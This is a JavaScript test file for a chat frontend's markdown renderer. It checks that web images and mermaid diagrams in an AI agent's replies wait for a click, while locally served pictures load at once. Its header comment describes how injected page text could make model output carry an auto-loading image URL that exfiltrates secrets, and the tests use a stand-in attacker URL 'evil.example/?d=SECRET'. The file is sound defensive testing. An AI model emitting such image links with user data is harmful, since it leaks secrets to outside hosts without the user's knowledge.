// Web pictures and diagrams in a reply wait for a click: model output can carry text from any page the agent read, so
// an auto-loading ![](https://host/?d=<secret>) would leak data with no user action. Pictures this computer serves load
// at once. Run: NODE_PATH=<jsdom> node ci/mdimages.test.js
const fs = require("fs"), path = require("path");
const { JSDOM } = require("jsdom");
const dist = path.join(__dirname, "..", "frontend", "dist");
let fails = 0, n = 0;
const ok = (cond, msg) => { n++; if (!cond) { fails++; console.log("FAIL " + msg); } else console.log("ok   " + msg); };

const dom = new JSDOM("<!doctype html><body></body>", { runScripts: "outside-only" });
const w = dom.window, d = w.document;
w.eval(fs.readFileSync(path.join(dist, "md.js"), "utf8"));
const MD = w.MD;
const box = html => { const el = d.createElement("div"); el.className = "md"; el.innerHTML = html; d.body.append(el); return el; };

const leak = "https://evil.example/x.png?d=SECRET";
let el = box(MD.render("![chart](" + leak + ")\n\nSome words."));
let imgs = [...el.querySelectorAll("img")];
ok(imgs.length === 1, "one picture drawn");
ok(imgs.every(i => !String(i.getAttribute("src")).startsWith("https://")), "a web picture is not fetched on render: " + imgs.map(i => i.getAttribute("src").slice(0, 30)));
ok(imgs[0].dataset.src === leak && imgs[0].classList.contains("rext"), "the real address waits in data-src");
ok(/evil\.example/.test(imgs[0].title), "the placeholder names the host it would load from");

el = box(MD.render("![a](https://a.example/1.png)\n![b](https://b.example/2.png)"));
ok(el.querySelectorAll("img.rext").length === 2, "every web picture in a group is held");
MD.loadHeld(el);
imgs = [...el.querySelectorAll("img")];
ok(imgs.every(i => /^https:\/\/[ab]\.example\//.test(i.getAttribute("src")) && !i.dataset.src && !i.classList.contains("rext")), "loadHeld loads them all after the click");

el = box(MD.render("![chart](/csvkit/chart/0123456789abcdef.png)\n\n![x](/argus/img/0123456789abcdef.png)"));
imgs = [...el.querySelectorAll("img")];
ok(imgs.length === 2 && imgs.every(i => i.getAttribute("src").startsWith("/") && !i.classList.contains("rext")), "pictures served by this computer load at once");

el = box(MD.render("```mermaid\ngraph TD; A-->B\n```"));
const dg = el.querySelector(".dimg img");
ok(dg && !dg.getAttribute("src").startsWith("https://mermaid.ink") && /mermaid\.ink/.test(dg.dataset.src || ""), "a diagram is not sent to mermaid.ink until clicked");

ok(!/<img[^>]+src="https?:/i.test(MD.render("text ![p](https://evil.example/?d=1) inline")), "an inline picture is never an auto-loading img");

console.log(`${n - fails}/${n} passed`);
process.exit(fails ? 1 : 0);
